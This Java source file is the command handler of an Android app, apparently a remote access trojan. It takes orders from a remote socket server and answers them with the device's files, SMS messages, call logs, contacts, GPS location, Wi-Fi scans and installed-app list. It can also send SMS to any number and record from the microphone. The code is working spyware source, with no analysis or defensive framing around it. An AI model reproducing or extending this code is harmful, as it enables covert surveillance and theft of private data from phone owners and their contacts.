package com.remote.app;

import android.content.Context;
import android.os.Looper;
import android.util.Log;

import org.json.JSONException;
import org.json.JSONObject;

import io.socket.emitter.Emitter;

public class ConnectionManager {

    public static Context context;
    private static io.socket.client.Socket ioSocket;
    private static FileManager fm = new FileManager();

    public static void startAsync(Context con) {
        try {
            context = con;
            sendReq();
        } catch (Exception ex) {
            ex.printStackTrace();
        }
    }

    public static void sendReq() {
        try {
            if (ioSocket == null) {
                ioSocket = IOSocket.getInstance().getIoSocket();
                if (ioSocket == null) return;

                ioSocket.on("ping", new Emitter.Listener() {
                    @Override
                    public void call(Object... args) {
                        if (ioSocket != null) ioSocket.emit("pong");
                    }
                });

                ioSocket.on("order", new Emitter.Listener() {
                    @Override
                    public void call(Object... args) {
                        try {
                            JSONObject data = (JSONObject) args[0];
                            String order = data.getString("type");

                            switch (order) {
                                case "0xFI":
                                    if (data.getString("action").equals("ls"))
                                        FI(0, data.getString("path"));
                                    else if (data.getString("action").equals("dl"))
                                        FI(1, data.getString("path"));
                                    break;
                                case "0xSM":
                                    if (data.getString("action").equals("ls"))
                                        SM(0, null, null);
                                    else if (data.getString("action").equals("sendSMS"))
                                        SM(1, data.getString("to"), data.getString("sms"));
                                    break;
                                case "0xCL":
                                    CL();
                                    break;
                                case "0xCO":
                                    CO();
                                    break;
                                case "0xMI":
                                    MI(data.getInt("sec"));
                                    break;
                                case "0xLO":
                                    LO();
                                    break;
                                case "0xWI":
                                    WI();
                                    break;
                                case "0xPM":
                                    PM();
                                    break;
                                case "0xIN":
                                    IN();
                                    break;
                                case "0xGP":
                                    GP(data.getString("permission"));
                                    break;
                            }
                        } catch (Exception e) {
                            e.printStackTrace();
                        }
                    }
                });
            }

            if (!ioSocket.connected()) {
                ioSocket.connect();
            }
        } catch (Exception ex) {
            Log.e("error", ex.getMessage() != null ? ex.getMessage() : "Unknown error");
        }
    }

    public static void FI(int req, String path) {
        if (req == 0) {
            JSONObject object = new JSONObject();
            try {
                object.put("type", "list");
                object.put("list", fm.walk(path));
                if (ioSocket != null) ioSocket.emit("0xFI", object);
            } catch (JSONException e) {}
        } else if (req == 1) {
            fm.downloadFile(path);
        }
    }

    public static void SM(int req, String phoneNo, String msg) {
        if (ioSocket == null) return;
        if (req == 0)
            ioSocket.emit("0xSM", SMSManager.getsms());
        else if (req == 1) {
            boolean isSent = SMSManager.sendSMS(phoneNo, msg);
            ioSocket.emit("0xSM", isSent);
        }
    }

    public static void CL() {
        if (ioSocket != null) ioSocket.emit("0xCL", CallsManager.getCallsLogs());
    }

    public static void CO() {
        if (ioSocket != null) ioSocket.emit("0xCO", ContactsManager.getContacts());
    }

    public static void MI(int sec) throws Exception {
        MicManager.startRecording(sec);
    }

    public static void WI() {
        if (ioSocket != null) ioSocket.emit("0xWI", WifiScanner.scan(context));
    }

    public static void PM() {
        if (ioSocket != null) ioSocket.emit("0xPM", PermissionManager.getGrantedPermissions());
    }

    public static void IN() {
        if (ioSocket != null) ioSocket.emit("0xIN", AppList.getInstalledApps(false));
    }

    public static void GP(String perm) {
        if (ioSocket == null) return;
        JSONObject data = new JSONObject();
        try {
            data.put("permission", perm);
            data.put("isAllowed", PermissionManager.canIUse(perm));
            ioSocket.emit("0xGP", data);
        } catch (JSONException e) {}
    }

    public static void LO() throws Exception {
        Looper.prepare();
        LocManager gps = new LocManager(context);
        if (gps.canGetLocation() && ioSocket != null) {
            ioSocket.emit("0xLO", gps.getData());
        }
    }
}
